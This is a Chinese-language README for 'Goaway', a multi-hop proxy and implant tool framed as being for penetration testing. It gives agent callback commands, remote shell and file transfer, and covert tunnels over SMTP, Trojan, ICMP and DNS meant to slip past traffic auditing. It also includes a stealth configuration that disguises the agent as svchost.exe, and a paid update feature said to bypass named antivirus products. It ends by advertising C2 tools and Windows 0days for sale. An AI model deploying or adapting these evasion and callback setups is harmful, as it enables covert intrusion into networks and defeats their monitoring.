# Goaway

> 深度开发的多级代理工具，专为渗透测试与内网渗透设计

[English](README.md) | **[中文](README_CN.md)** | [Deutsch](README_DE.md) | [Français](README_FR.md) | [日本語](README_JP.md) | [한국어](README_KO.md) | [Русский](README_RU.md)

Goaway V2.2经过多轮安全加固、协议伪装增强和功能拓展的深度定制版本。在保持原有架构的同时，新增 SMTP 流量伪装、HMAC-SHA256 预认证、HKDF 密钥派生、CRC32 消息校验、HTTP 代理、自动免杀更新等高级功能，适用于更严格的流量审计与安全检测环境。

---

## 特性

### 原版特性

- 管理端友好的交互界面，支持命令补全/历史
- 一目了然的节点树管理
- 丰富的节点信息展示
- 节点间正向/反向连接
- 节点间支持重连
- 节点间可通过 SOCKS5/HTTP 代理进行连接
- 节点间可通过 SSH 隧道连接
- 节点间流量可选择 TCP/WS/SMTP
- 多级 SOCKS5 流量代理转发，支持 UDP/TCP、IPv4/IPv6
- 节点支持 SSH 访问远程主机
- 远程 Shell
- 上传及下载文件
- 端口本地/远程映射
- 节点可端口复用
- 自由开关各类服务
- 节点间相互认证
- 节点间流量以 TLS/AES-256-GCM 进行加密
- 多平台支持（Linux/Mac/Windows/MIPS/ARM）

### 增强特性二

- **SMTP 流量伪装**：节点间流量呈现为 SMTP 邮件会话，便于过 DPI/流量审计
- **Admin 心跳间隔可调**：`--heartbeat-interval` 参数，默认 10 秒
- **Agent 延迟上线**：`--delay` 参数，首次回连前随机等待 0~N 秒
- **Banner 版本标识**：V2.2

### 增强特性三

- **HMAC-SHA256 预认证**：替换 MD5，引入时间戳防重放（±60 秒窗口）
- **HKDF-SHA256 密钥派生**：替换零填充，增强 AES 密钥强度
- **CRC32 消息完整性校验**：Header 增加 Checksum 字段
- **SMTP 伪装增强**：多行 250 响应、crypto/rand 随机数、邮件头随机化、`--smtp-domain`/`--smtp-jitter` 参数
- **WebSocket 路径自定义**：`--ws-path`/`--ws-protocol` 参数，递归深度限制（最大 8 层）
- **YAML 配置文件支持**：`--config` 参数
- **令牌桶带宽限制**：`--bandwidth` 参数
- **结构化日志系统**：`--log-level`/`--log-file` 参数
- **HTTP 代理支持**：`httpproxy` 命令，支持 CONNECT 方法
- **优雅关闭**：`--grace-timeout` 参数
- **文件传输 MD5 校验**：上传/下载自动验证文件完整性
- **Shell 超时控制**：`--shell-timeout` 参数
- **进程名伪装**：`--procname` 参数
- **TLS 自定义证书**：`--cert`/`--key` 参数
- **SOCKS5 TCPBind**：完整 RFC 1928 实现
- **自动免杀更新**：`--update` 参数

### 增强特性四

- **Trojan 协议**：完全复用 TLS/HTTPS 流量特征，DPI 几乎无法识别，穿透能力拉满，适配多层防火墙场景
- **VMess/VLESS 协议**：支持 TCP/WS 传输层，TLS 加密、流量伪装、多路复用，多层级下性能与隐蔽性均衡
- **SSH 隧道增强**：ProxyJump/ProxyCommand 多跳级联、双向端口转发、SSH over HTTPS、证书认证、ControlMaster 多路复用
- **WireGuard 三层隧道**：轻量高性能、原生加密（ChaCha20-Poly1305）、NAT 穿透、多级对等体级联
- **IPSec（IKEv2）三层隧道**：等保合规、AES-256-GCM 强加密、细粒度访问控制、多级隧道嵌套、断线重连、NAT 穿透
- **ICMP 隧道**：内网仅允许 ICMP 的极端场景，通过 ICMP Echo 报文封装代理流量，实现多层级穿透
- **DNS 隧道**：DoH/DoT 加密 DNS 转发 + DNS 报文封装代理流量，解决 DNS 劫持与极端场景穿透

---

## 编译

### 使用 Makefile

```bash
make              # 编译所有平台
make linux_admin  # 仅编译 Linux admin
make linux_agent  # 仅编译 Linux agent
make windows_admin # 仅编译 Windows admin
make windows_agent # 仅编译 Windows agent
```

### 手动编译

```bash
# Windows x64
CGO_ENABLED=0 GOOS=windows GOARCH=amd64 go build -trimpath -ldflags "-w -s" -o goaway_admin.exe admin/admin_win.go
CGO_ENABLED=0 GOOS=windows GOARCH=amd64 go build -trimpath -ldflags "-w -s" -o goaway_agent.exe agent/agent.go

# Linux x64
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build -trimpath -ldflags "-w -s" -o goaway_admin admin/admin.go
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build -trimpath -ldflags "-w -s" -o goaway_agent agent/agent.go
```

---

## 使用方法

### 角色

Goaway 包含两种角色：

- `admin` — 渗透测试者使用的主控端
- `agent` — 渗透测试者部署的被控端

### 名词定义

- **节点**：指 admin 或 agent
- **主动模式**：当前节点主动连接另一个节点
- **被动模式**：当前节点监听某个端口，等待另一个节点连接
- **上游**：当前节点与父节点之间的流量
- **下游**：当前节点与所有子节点之间的流量

### 快速启动

```bash
# admin 被动监听
./goaway_admin -l 9999 -s 123

# agent 主动连接
./goaway_agent -c <admin_ip>:9999 -s 123
```

---

## 参数详解

### Admin 参数

| 参数 | 说明 |
|------|------|
| `-l` | 被动模式监听地址 `[ip]:<port>` |
| `-s` | 通信加密密钥，所有节点必须一致 |
| `-c` | 主动模式目标节点地址 |
| `--socks5-proxy` | SOCKS5 代理地址 |
| `--socks5-proxyu` | SOCKS5 代理用户名 |
| `--socks5-proxyp` | SOCKS5 代理密码 |
| `--http-proxy` | HTTP 代理地址 |
| `--down` | 下游协议类型，默认 raw，可选 `ws`/`smtp`/`trojan`/`vmess`/`vless`/`ssh`/`wireguard`/`ipsec`/`icmp`/`dns` |
| `--tls-enable` | 启用 TLS 加密 |
| `--domain` | TLS SNI / WebSocket 域名 |
| `--heartbeat` | 开启心跳包 |
| `-smtp` | 下游 SMTP 伪装（等同于 `--down smtp`） |
| `--heartbeat-interval` | 心跳间隔秒数（默认 10，须与 `--heartbeat` 同用） |
| `--cert` | TLS 证书文件路径 |
| `--key` | TLS 密钥文件路径 |
| `--smtp-domain` | SMTP 伪装域名 |
| `--smtp-jitter` | SMTP 发送抖动毫秒数（默认 60） |
| `--ws-path` | WebSocket 升级路径（默认 `/api/v1/stream`） |
| `--ws-protocol` | WebSocket 子协议 |
| `--config` | YAML 配置文件路径 |
| `--bandwidth` | 带宽限制（如 `100KB`、`1MB`） |
| `--log-level` | 日志级别：silent/error/warn/info/debug |
| `--log-file` | 日志文件路径 |
| `--grace-timeout` | 优雅关闭超时秒数（默认 5） |
| `--update` | 启用VIP免杀更新 |
| `--trojan-pass` | Trojan 协议密码 |
| `--trojan-sni` | Trojan TLS SNI 域名 |
| `--vmess-uuid` | VMess 协议 UUID |
| `--vmess-alterid` | VMess alter ID（默认 0） |
| `--vmess-security` | VMess 加密方式：aes-128-gcm/chacha20-poly1305/auto |
| `--vless-uuid` | VLESS 协议 UUID |
| `--vless-flow` | VLESS 流控（如 xtls-rprx-vision） |
| `--ssh-proxyjump` | SSH ProxyJump 跳板链（user@host:port,...） |
| `--ssh-over-https` | SSH over HTTPS 封装 |
| `--ssh-cert` | SSH 证书文件路径 |
| `--ssh-mux` | 启用 SSH ControlMaster 多路复用 |
| `--wg-privatekey` | WireGuard 私钥 |
| `--wg-publickey` | WireGuard 对端公钥 |
| `--wg-endpoint` | WireGuard 对端地址 |
| `--wg-allowedips` | WireGuard 允许 IP（默认 0.0.0.0/0） |
| `--wg-listenport` | WireGuard 本地监听端口 |
| `--wg-keepalive` | WireGuard 保活间隔秒数（默认 25） |
| `--ipsec-presharedkey` | IPSec 预共享密钥 |
| `--ipsec-leftcert` | IPSec 左端证书路径 |
| `--ipsec-rightcert` | IPSec 右端证书路径 |
| `--ipsec-ike` | IPSec IKE 提案（默认 aes256gcm16-sha2_256-modp2048） |
| `--ipsec-esp` | IPSec ESP 提案（默认 aes256gcm16-sha2_256） |
| `--icmp-server` | ICMP 隧道服务器地址 |
| `--icmp-size` | ICMP 隧道包大小（默认 1024） |
| `--dns-domain` | DNS 隧道域名 |
| `--dns-doh` | 使用 DNS over HTTPS |
| `--dns-dot` | 使用 DNS over TLS |
| `--dns-upstream` | DNS 上游服务器地址 |

### Agent 参数

| 参数 | 说明 |
|------|------|
| `-l` | 被动模式监听地址 `[ip]:<port>` |
| `-s` | 通信加密密钥 |
| `-c` | 主动模式目标节点地址 |
| `--socks5-proxy` | SOCKS5 代理地址 |
| `--socks5-proxyu` | SOCKS5 代理用户名 |
| `--socks5-proxyp` | SOCKS5 代理密码 |
| `--http-proxy` | HTTP 代理地址 |
| `--reconnect` | 重连时间间隔（秒） |
| `--rehost` | 端口复用 IP 地址 |
| `--report` | 端口复用端口号 |
| `--up` | 上游协议类型，默认 raw，可选 `ws`/`smtp`/`trojan`/`vmess`/`vless`/`ssh`/`wireguard`/`ipsec`/`icmp`/`dns` |
| `--down` | 下游协议类型，默认 raw，可选 `ws`/`smtp`/`trojan`/`vmess`/`vless`/`ssh`/`wireguard`/`ipsec`/`icmp`/`dns` |
| `--cs` | Shell 编码，默认 utf-8，可选 gbk |
| `--tls-enable` | 启用 TLS 加密 |
| `--domain` | TLS SNI / WebSocket 域名 |
| `-smtp` | 上游 SMTP 伪装（等同于 `--up smtp`） |
| `--delay` | 首次回连前随机等待 0~N 秒 |
| `--cert` | TLS 证书文件路径 |
| `--key` | TLS 密钥文件路径 |
| `--smtp-domain` | SMTP 伪装域名 |
| `--smtp-jitter` | SMTP 发送抖动毫秒数（默认 60） |
| `--ws-path` | WebSocket 升级路径（默认 `/api/v1/stream`） |
| `--ws-protocol` | WebSocket 子协议 |
| `--config` | YAML 配置文件路径 |
| `--bandwidth` | 带宽限制（如 `100KB`、`1MB`） |
| `--log-level` | 日志级别：silent/error/warn/info/debug |
| `--log-file` | 日志文件路径 |
| `--grace-timeout` | 优雅关闭超时秒数（默认 5） |
| `--shell-timeout` | Shell 命令超时秒数（0=无限） |
| `--procname` | 进程名伪装 |
| `--update` | 启用VIP免杀更新 |
| `--trojan-pass` | Trojan 协议密码 |
| `--trojan-sni` | Trojan TLS SNI 域名 |
| `--vmess-uuid` | VMess 协议 UUID |
| `--vmess-alterid` | VMess alter ID（默认 0） |
| `--vmess-security` | VMess 加密方式：aes-128-gcm/chacha20-poly1305/auto |
| `--vless-uuid` | VLESS 协议 UUID |
| `--vless-flow` | VLESS 流控（如 xtls-rprx-vision） |
| `--ssh-proxyjump` | SSH ProxyJump 跳板链（user@host:port,...） |
| `--ssh-over-https` | SSH over HTTPS 封装 |
| `--ssh-cert` | SSH 证书文件路径 |
| `--ssh-mux` | 启用 SSH ControlMaster 多路复用 |
| `--wg-privatekey` | WireGuard 私钥 |
| `--wg-publickey` | WireGuard 对端公钥 |
| `--wg-endpoint` | WireGuard 对端地址 |
| `--wg-allowedips` | WireGuard 允许 IP（默认 0.0.0.0/0） |
| `--wg-listenport` | WireGuard 本地监听端口 |
| `--wg-keepalive` | WireGuard 保活间隔秒数（默认 25） |
| `--ipsec-presharedkey` | IPSec 预共享密钥 |
| `--ipsec-leftcert` | IPSec 左端证书路径 |
| `--ipsec-rightcert` | IPSec 右端证书路径 |
| `--ipsec-ike` | IPSec IKE 提案（默认 aes256gcm16-sha2_256-modp2048） |
| `--ipsec-esp` | IPSec ESP 提案（默认 aes256gcm16-sha2_256） |
| `--icmp-server` | ICMP 隧道服务器地址 |
| `--icmp-size` | ICMP 隧道包大小（默认 1024） |
| `--dns-domain` | DNS 隧道域名 |
| `--dns-doh` | 使用 DNS over HTTPS |
| `--dns-dot` | 使用 DNS over TLS |
| `--dns-upstream` | DNS 上游服务器地址 |

---

## SMTP 流量伪装

### 原理

节点间 TCP 流量在链路上呈现为 SMTP 邮件会话，过 DPI、流量审计或安全设备时更易被识别为"正常发邮件"。

| 环节 | 说明 |
|------|------|
| 握手 | 服务端 `220 ... ESMTP`，客户端 `EHLO <随机>`，服务端多行 `250-XXX` 响应 |
| 每条消息 | `MAIL FROM` / `RCPT TO` / `DATA`，正文随机 Subject + base64(payload)，以 `\r\n.\r\n` 结束 |
| 节奏 | 发送前 0~N ms 随机时延（`--smtp-jitter`），打散时序 |

### 使用要点

Admin 与 Agent **必须同时选 SMTP**（不能一端 SMTP 一端 raw）。

```bash
# Admin
./goaway_admin -l 9999 -s 123 --smtp

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --smtp
```

### SMTP 增强参数

```bash
# 自定义邮件域名
./goaway_admin -l 9999 -s 123 --smtp --smtp-domain mail.example.com

# 自定义发送抖动范围
./goaway_agent -c 192.168.1.100:9999 -s 123 --smtp --smtp-jitter 120
```

**YAML 配置文件**：`config/smtp_tls.yaml`

```bash
./goaway_admin --config config/smtp_tls.yaml
./goaway_agent --config config/smtp_tls.yaml
```

---

## 自动VIP免杀更新

启用 `--update` 参数后，会自动发送已经开通VIP免杀更新权限的硬件信息到实时VIP免杀版本更新服务器。可以下载更新能够bypass 猎鹰、火眼、趋势、卡巴斯基等安全软件的检测。

```bash
./goaway_agent --update

./goaway_admin --update 
```

---

## 安全特性

### Trojan 协议

完全复用 TLS/HTTPS 流量特征，DPI 几乎无法识别。Trojan 使用 SHA224 密码哈希认证，流量呈现为标准 HTTPS。

```bash
# Admin
./goaway_admin -l 9999 -s 123 --down trojan --trojan-pass mypassword --trojan-sni example.com

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --up trojan --trojan-pass mypassword --trojan-sni example.com
```

**YAML 配置文件**：`config/trojan.yaml`

```bash
./goaway_admin --config config/trojan.yaml
./goaway_agent --config config/trojan.yaml
```

### VMess/VLESS 协议

VMess 支持 AES-128-GCM/Chacha20-Poly1305 加密，VLESS 依赖外层 TLS 加密，轻量高效。

```bash
# VMess
./goaway_agent -c 192.168.1.100:9999 -s 123 --up vmess --vmess-uuid "uuid-here" --vmess-security aes-128-gcm

# VLESS
./goaway_agent -c 192.168.1.100:9999 -s 123 --up vless --vless-uuid "uuid-here" --vless-flow xtls-rprx-vision
```

**YAML 配置文件**：`config/vmess.yaml` / `config/vless.yaml`

```bash
./goaway_agent --config config/vmess.yaml
./goaway_agent --config config/vless.yaml
```

### SSH 隧道增强

支持 ProxyJump 多跳级联、SSH over HTTPS、证书认证和 ControlMaster 多路复用。

```bash
# ProxyJump 多跳级联
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ssh --ssh-proxyjump "user1@jump1:22,user2@jump2:22"

# SSH over HTTPS
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ssh --ssh-over-https

# 证书认证 + 多路复用
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ssh --ssh-cert /path/to/cert --ssh-mux
```

**YAML 配置文件**：`config/ssh_tunnel.yaml`

```bash
./goaway_agent --config config/ssh_tunnel.yaml
```

### WireGuard 三层隧道

轻量高性能，原生 ChaCha20-Poly1305 加密，NAT 穿透能力强。

```bash
# Admin
./goaway_admin -l 9999 -s 123 --down wireguard --wg-privatekey <key> --wg-publickey <peer-key> --wg-endpoint 192.168.1.100:51820

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --up wireguard --wg-privatekey <key> --wg-publickey <peer-key> --wg-endpoint 10.0.0.1:51820
```

**YAML 配置文件**：`config/wireguard.yaml`

```bash
./goaway_admin --config config/wireguard.yaml
./goaway_agent --config config/wireguard.yaml
```

### IPSec（IKEv2）三层隧道

支持 AES-256-GCM 强加密、断线重连和 NAT 穿透。

```bash
# Admin
./goaway_admin -l 9999 -s 123 --down ipsec --ipsec-presharedkey mypsk --ipsec-ike aes256gcm16-sha2_256-modp2048

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ipsec --ipsec-presharedkey mypsk
```

**YAML 配置文件**：`config/ipsec.yaml`

```bash
./goaway_admin --config config/ipsec.yaml
./goaway_agent --config config/ipsec.yaml
```

### ICMP 隧道

内网仅允许 ICMP 的极端场景，通过 ICMP Echo 报文封装代理流量。

```bash
# Admin
./goaway_admin -l 9999 -s 123 --down icmp --icmp-server 0.0.0.0

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --up icmp --icmp-server 192.168.1.100
```

**YAML 配置文件**：`config/icmp.yaml`

```bash
./goaway_admin --config config/icmp.yaml
./goaway_agent --config config/icmp.yaml
```

### DNS 隧道

支持 DoH/DoT 加密 DNS 转发和 DNS 报文封装代理流量。

```bash
# DNS 隧道
./goaway_agent -c 192.168.1.100:9999 -s 123 --up dns --dns-domain tunnel.example.com

# DoH 加密 DNS
./goaway_agent -c 192.168.1.100:9999 -s 123 --up dns --dns-domain tunnel.example.com --dns-doh --dns-upstream dns.google

# DoT 加密 DNS
./goaway_agent -c 192.168.1.100:9999 -s 123 --up dns --dns-domain tunnel.example.com --dns-dot --dns-upstream dns.google
```

**YAML 配置文件**：`config/dns.yaml`

```bash
./goaway_agent --config config/dns.yaml
```

### HMAC-SHA256 预认证

替换原版 MD5 认证，使用 HMAC-SHA256 生成 32 字节认证令牌，并引入 8 字节时间戳防重放攻击（±60 秒窗口）。

### HKDF-SHA256 密钥派生

AES 密钥派生从零填充升级为 HKDF-SHA256，使用 `goaway-aes-key` 作为 salt，`V2.2` 作为 info 参数，大幅增强密钥空间。

### CRC32 消息校验

消息 Header 增加 Checksum 字段，在 `ConstructData` 时计算，`DeconstructData` 时验证，确保消息完整性。

### TLS 自定义证书

支持使用自定义 TLS 证书替代动态生成证书，提高隐蔽性：

```bash
# Admin
./goaway_admin -l 9999 -s 123 --tls-enable --cert config/server.crt --key config/server.key

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --tls-enable --domain example.com --cert ca.crt
```

**YAML 配置文件**：`config/smtp_tls.yaml`（包含 TLS 配置示例）

---

## 端口复用

### SO_REUSEPORT/SO_REUSEADDR 模式

主要支持 Windows、macOS 环境，Linux 亦可但限制较多。

```bash
# Admin
./goaway_admin -c 192.168.0.105:80 -s 123

# Agent
./goaway_agent --report 80 --rehost 192.168.0.105 -s 123
```

**YAML 配置文件**：`config/port_reuse.yaml`

```bash
./goaway_agent --config config/port_reuse.yaml
```

### IPTABLES 模式

仅支持 Linux，需 root 权限。

```bash
# Agent
./goaway_agent --report 22 -l 10000 -s 123

# 启用端口复用规则
python script/reuse.py --start --rhost xxx.xxx.xxx.xxx --rport 22

# 关闭端口复用规则
python script/reuse.py --stop --rhost xxx.xxx.xxx.xxx --rport 22
```

---

## 多级网络构建

```bash
# Step 1: Admin 监听
./goaway_admin -l 9999 -s 123

# Step 2: Agent-1 连接 Admin
./goaway_agent -c 127.0.0.1:9999 -s 123

# Step 3: Agent-2 被动监听
./goaway_agent -l 10000 -s 123

# Step 4: 在 Admin 中将 Agent-2 加入网络
# 输入: use 0 -> connect <agent2_ip>:10000

# Step 5: 也可让 Agent-1 监听新端口
# 输入: use 0 -> listen -> 选择 1.Normal Passive -> 输入 10001

# Step 6: Agent-3 连接 Agent-1
./goaway_agent -c 127.0.0.1:10001 -s 123
```

---

## 完整使用示例

### SMTP + TLS + 心跳

```bash
# Admin（监听 1592，密钥 123，SMTP + TLS + 心跳）
./goaway_admin -l 1592 -s 123 --smtp --tls-enable --heartbeat --heartbeat-interval 30

# Agent（连 192.168.1.100:1592，延迟 0~120 秒再连）
./goaway_agent -c 192.168.1.100:1592 -s 123 --smtp --tls-enable --domain 192.168.1.100 --delay 120
```

### WebSocket + 自定义路径 + 带宽限制

```bash
# Admin
./goaway_admin -l 8080 -s 123 --down ws --ws-path /api/chat --bandwidth 100KB

# Agent
./goaway_agent -c 192.168.1.100:8080 -s 123 --up ws --ws-path /api/chat
```

**YAML 配置文件**：`config/websocket.yaml`

```bash
./goaway_admin --config config/websocket.yaml
./goaway_agent --config config/websocket.yaml
```

### 隐蔽渗透配置

```bash
# 进程伪装 + 延迟上线 + 静默日志
./goaway_agent -c 192.168.1.100:9999 -s 123 --up smtp --smtp-domain mail.corporate.com --tls-enable --domain mail.corporate.com --procname svchost.exe --delay 300 --log-level silent --bandwidth 200KB
```

**YAML 配置文件**：`config/stealth.yaml`

```bash
./goaway_agent --config config/stealth.yaml
```

### 代理链配置

```bash
# 通过 SOCKS5 代理连接
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ws --socks5-proxy 127.0.0.1:1080 --socks5-proxyu user --socks5-proxyp pass
```

**YAML 配置文件**：`config/proxy_chain.yaml`

```bash
./goaway_agent --config config/proxy_chain.yaml
```

### 多级网络配置

**YAML 配置文件**：`config/multi_hop.yaml` / `config/basic.yaml`

```bash
# Admin 使用基础配置
./goaway_admin --config config/basic.yaml

# Agent 使用多级网络配置
./goaway_agent --config config/multi_hop.yaml
```

### YAML 配置文件总览

所有配置文件位于 `config/` 目录，使用 `--config` 参数加载：

| 配置文件 | 说明 | 适用角色 |
|----------|------|----------|
| `config/basic.yaml` | 基础 Admin/Agent 配置 | Admin |
| `config/smtp_tls.yaml` | SMTP + TLS + 心跳配置 | Admin/Agent |
| `config/websocket.yaml` | WebSocket 自定义路径 + 带宽限制 | Admin/Agent |
| `config/trojan.yaml` | Trojan 协议配置 | Admin/Agent |
| `config/vmess.yaml` | VMess 协议配置 | Agent |
| `config/vless.yaml` | VLESS 协议配置 | Agent |
| `config/ssh_tunnel.yaml` | SSH 隧道配置 | Agent |
| `config/wireguard.yaml` | WireGuard 三层隧道配置 | Admin/Agent |
| `config/ipsec.yaml` | IPSec（IKEv2）隧道配置 | Admin/Agent |
| `config/icmp.yaml` | ICMP 隧道配置 | Admin/Agent |
| `config/dns.yaml` | DNS 隧道配置（含 DoH/DoT） | Agent |
| `config/multi_hop.yaml` | 多级网络混合协议配置 | Admin/Agent |
| `config/stealth.yaml` | 隐蔽渗透配置（进程伪装+延迟+静默） | Agent |
| `config/port_reuse.yaml` | 端口复用配置 | Agent |
| `config/proxy_chain.yaml` | SOCKS5/HTTP 代理链配置 | Agent |

```yaml
# config/basic.yaml 示例
listen: "9999"
secret: "mypassword"
heartbeat: true
heartbeat_interval: 30
log_level: "warn"
grace_timeout: 5
```

```bash
./goaway_admin --config config/basic.yaml
```

---

## 命令参考

### 主面板命令

| 命令 | 说明 |
|------|------|
| `help` | 显示帮助信息 |
| `detail` | 显示在线节点详情 |
| `topo` | 显示节点拓扑 |
| `use <id>` | 选择目标节点 |
| `exit` | 退出 Goaway |

### 节点面板命令

| 命令 | 说明 |
|------|------|
| `help` | 显示帮助信息 |
| `status` | 显示节点状态（socks/forward/backward） |
| `listen` | 在当前节点启动端口监听 |
| `addmemo <string>` | 添加节点备注 |
| `delmemo` | 删除节点备注 |
| `ssh <ip:port>` | 通过当前节点启动 SSH |
| `shell` | 在当前节点启动交互式 Shell |
| `socks <lport> [user] [pass]` | 启动 SOCKS5 代理 |
| `stopsocks` | 关闭 SOCKS5 服务 |
| `httpproxy <lport>` | 启动 HTTP 代理 |
| `connect <ip:port>` | 连接新节点 |
| `sshtunnel <ip:sshport> <agent port>` | 通过 SSH 隧道添加节点 |
| `upload <local> <remote>` | 上传文件 |
| `download <remote> <local>` | 下载文件 |
| `forward <lport> <ip:port>` | 正向端口映射 |
| `stopforward` | 关闭正向映射 |
| `backward <rport> <lport>` | 反向端口映射 |
| `stopbackward` | 关闭反向映射 |
| `shutdown` | 终止当前节点 |
| `back` | 返回上级面板 |
| `exit` | 退出 Goaway |

---

## 重连机制

- 主动模式且未设置 `--reconnect` 的节点，父节点掉线后会主动退出
- 设置了 `--reconnect` 的节点，会按指定间隔尝试重连
- 被动模式启动的节点不会主动退出，会重新监听端口等待连接
- 重连时请务必连接缺失链的**头节点**

---

## 注意事项

1. **TLS 一致性**：Admin 与 Agent 必须同时启用或同时禁用 `--tls-enable`
2. **SMTP 一致性**：两端必须一致选择 SMTP 或 raw，不能混用
3. **域名填写**：Agent 的 `--domain` 填 Admin 的 IP 或域名（TLS SNI）
4. **IPTABLES 清理**：`kill -9` 无法自动清理 iptables 规则，需手动运行 `reuse.py --stop`
5. **节点掉线**：节点掉线时，相关的 socks/forward/backward 服务会被强制停止
6. **文件校验**：上传/下载文件自动进行 MD5 完整性校验
7. **进程伪装**：`--procname` 可修改进程显示名称，增强隐蔽性

---

## 技术架构

```
┌─────────────┐         ┌─────────────┐         ┌─────────────┐
│   Admin     │◄───────►│   Agent-1   │◄───────►│   Agent-2   │
│  (控制端)    │         │   (节点)     │         │  (子节点)    │
└─────────────┘         └─────────────┘         └─────────────┘
```

### 核心模块

| 模块 | 路径 | 说明 |
|------|------|------|
| AES-256-GCM 加密 | `crypto/aes.go` | HKDF-SHA256 密钥派生 + AES-GCM 加解密 |
| Gzip 压缩 | `crypto/gzip.go` | 数据压缩/解压 |
| 预认证 | `share/preauth.go` | HMAC-SHA256 + 时间戳防重放 |
| 通信协议 | `protocol/` | Raw/WebSocket/SMTP/Trojan/VMess/VLESS/SSH/WireGuard/IPSec/ICMP/DNS |
| SOCKS5 代理 | `admin/handler/socks.go` + `agent/handler/socks.go` | 完整 RFC 1928 实现 |
| HTTP 代理 | `admin/handler/httpproxy.go` | CONNECT 方法支持 |
| 拓扑管理 | `admin/topology/topology.go` | 树状节点拓扑 |
| 端口复用 | `agent/initial/method.go` | SO_REUSEPORT + IPTABLES |
| VIP免杀更新 | `share/updater.go` | VIP 免杀更新检查 + 程序硬件校验 |
| 配置文件 | `share/config.go` | YAML 配置解析 |
| 日志系统 | `share/logger.go` | 结构化日志 |
| 带宽控制 | `share/ratelimit.go` | 令牌桶限速 |
| 进程伪装 | `share/stealth.go` | 进程名修改 |

---

# 如何开通VIP免杀更新
启用 `--update` 参数后，会自动发送已经开通VIP免杀更新权限的硬件信息到实时VIP免杀版本更新服务器。可以下载更新能够bypass 猎鹰、火眼、趋势、卡巴斯基等安全软件的检测。

- 如有新功能需求，联系`RutgerFlohil1@gmail.com`
- 开通VIP免杀更新权限，联系`RutgerFlohil1@gmail.com`
- C2 工具、Windows 0day等漏洞，联系`RutgerFlohil1@gmail.com`